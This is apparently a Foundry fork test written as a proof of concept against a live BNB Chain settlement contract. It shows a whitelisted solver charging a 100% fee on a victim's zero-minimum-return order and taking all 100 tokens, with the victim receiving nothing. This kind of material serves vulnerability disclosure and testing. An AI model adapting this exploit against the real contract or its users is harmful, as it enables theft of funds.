// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {ERC20 as OZERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "../src/Settlement.sol";
import "../src/libraries/OrderLib.sol";
import "../src/libraries/TradeLib.sol";
import "../src/libraries/InteractionLib.sol";
import "../src/libraries/SettlementTypes.sol";
import "../src/interfaces/IERC20.sol";

contract OfficialForkToken is OZERC20 {
    constructor(string memory name_, string memory symbol_) OZERC20(name_, symbol_) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IOfficialApproveProxy {
    function tokenApprove() external view returns (address);
}

contract OfficialSettlementForkTest is Test {
    using OrderLib for OrderLib.Data;
    using OrderLib for bytes;

    address constant OFFICIAL_SETTLEMENT = 0x25ED72C3f671b626810A6dB597DCFD50F215A423;
    address constant OFFICIAL_APPROVE_PROXY = 0xd99cAE3FAC551f6b6Ba7B9f19bDD316951eeEE98;
    address constant OFFICIAL_TOKEN_APPROVE = 0x2c34A2Fb1d0b4f55de51E1d0bDEfaDDce6b7cDD6;
    address constant REAL_SOLVER = 0xdB80e46A39E939B5DA0FE96cf3608b8d418CDA91;
    address constant OUR_NEW_SOLVER = 0xD5551DA81F06DC5fCaA4634A6a9Ab04E41B73a26;
    address constant VICTIM = 0x0000000000000000000000000000000000001001;
    string constant RPC = "https://bsc-dataseed.binance.org";

    Settlement settlement;
    OfficialForkToken inputToken;
    OfficialForkToken outputToken;

    function setUp() public {
        vm.createSelectFork(RPC);
        settlement = Settlement(payable(OFFICIAL_SETTLEMENT));
        assertTrue(settlement.isSolver(REAL_SOLVER));
        assertFalse(settlement.isSolver(OUR_NEW_SOLVER));
        assertEq(settlement.tokenApproveProxy(), OFFICIAL_APPROVE_PROXY);
        assertEq(IOfficialApproveProxy(OFFICIAL_APPROVE_PROXY).tokenApprove(), OFFICIAL_TOKEN_APPROVE);
        inputToken = new OfficialForkToken("Fork Input", "FIN");
        outputToken = new OfficialForkToken("Fork Output", "FOUT");
        inputToken.mint(VICTIM, 100 ether);
    }

    function testOfficialSettlementAllowsRealSolverToCharge100PercentWhenMinReturnZero() public {
        OrderLib.Data memory order = OrderLib.Data({
            fromTokenAddress: IERC20(address(inputToken)),
            toTokenAddress: IERC20(address(outputToken)),
            owner: VICTIM,
            receiver: VICTIM,
            fromTokenAmount: 100 ether,
            toTokenAmount: 0,
            validTo: uint32(block.timestamp + 1 days),
            appData: bytes32(0),
            swapMode: OrderLib.SWAPMODE_EXACTIN,
            partiallyFillable: false,
            commissionInfos: new OrderLib.CommissionInfo[](0)
        });
        bytes memory orderUid = new bytes(OrderLib.UID_LENGTH);
        orderUid.packOrderUidParams(order.hash(settlement.domainSeparator()), VICTIM, order.validTo);

        vm.startPrank(VICTIM);
        inputToken.approve(OFFICIAL_TOKEN_APPROVE, 100 ether);
        settlement.setPreSignature(orderUid, true);
        vm.stopPrank();

        IERC20[] memory tokens = new IERC20[](2);
        tokens[0] = order.fromTokenAddress;
        tokens[1] = order.toTokenAddress;
        uint256[] memory clearingPrices = new uint256[](2);
        clearingPrices[0] = 1;
        clearingPrices[1] = 1;

        TradeLib.Data[] memory trades = new TradeLib.Data[](1);
        trades[0] = TradeLib.Data({
            fromTokenAddressIndex: 0,
            toTokenAddressIndex: 1,
            owner: VICTIM,
            receiver: VICTIM,
            fromTokenAmount: order.fromTokenAmount,
            toTokenAmount: 0,
            validTo: order.validTo,
            appData: bytes32(0),
            flags: 0x60,
            executedAmount: order.fromTokenAmount,
            commissionInfos: new OrderLib.CommissionInfo[](0),
            signature: abi.encodePacked(VICTIM),
            solverFeeInfo: TradeLib.SolverFeeInfo({
                feePercent: 1_000_000_000,
                solverAddr: REAL_SOLVER,
                flag: uint256(1) << 255
            })
        });
        InteractionLib.Data[][3] memory interactions;
        SettlementTypes.SurplusFeeInfo memory surplusFeeInfo =
            SettlementTypes.SurplusFeeInfo({feePercent: 0, trimReceiver: address(0), flag: 0});

        vm.prank(REAL_SOLVER);
        settlement.settle(1, tokens, clearingPrices, trades, interactions, surplusFeeInfo);

        assertEq(inputToken.balanceOf(VICTIM), 0);
        assertEq(inputToken.balanceOf(REAL_SOLVER), 100 ether);
        assertEq(outputToken.balanceOf(VICTIM), 0);
        assertEq(inputToken.balanceOf(OFFICIAL_SETTLEMENT), 0);
        emit log_named_uint("Victim FIN spent", 100 ether);
        emit log_named_uint("Real solver FIN received", 100 ether);
    }
}
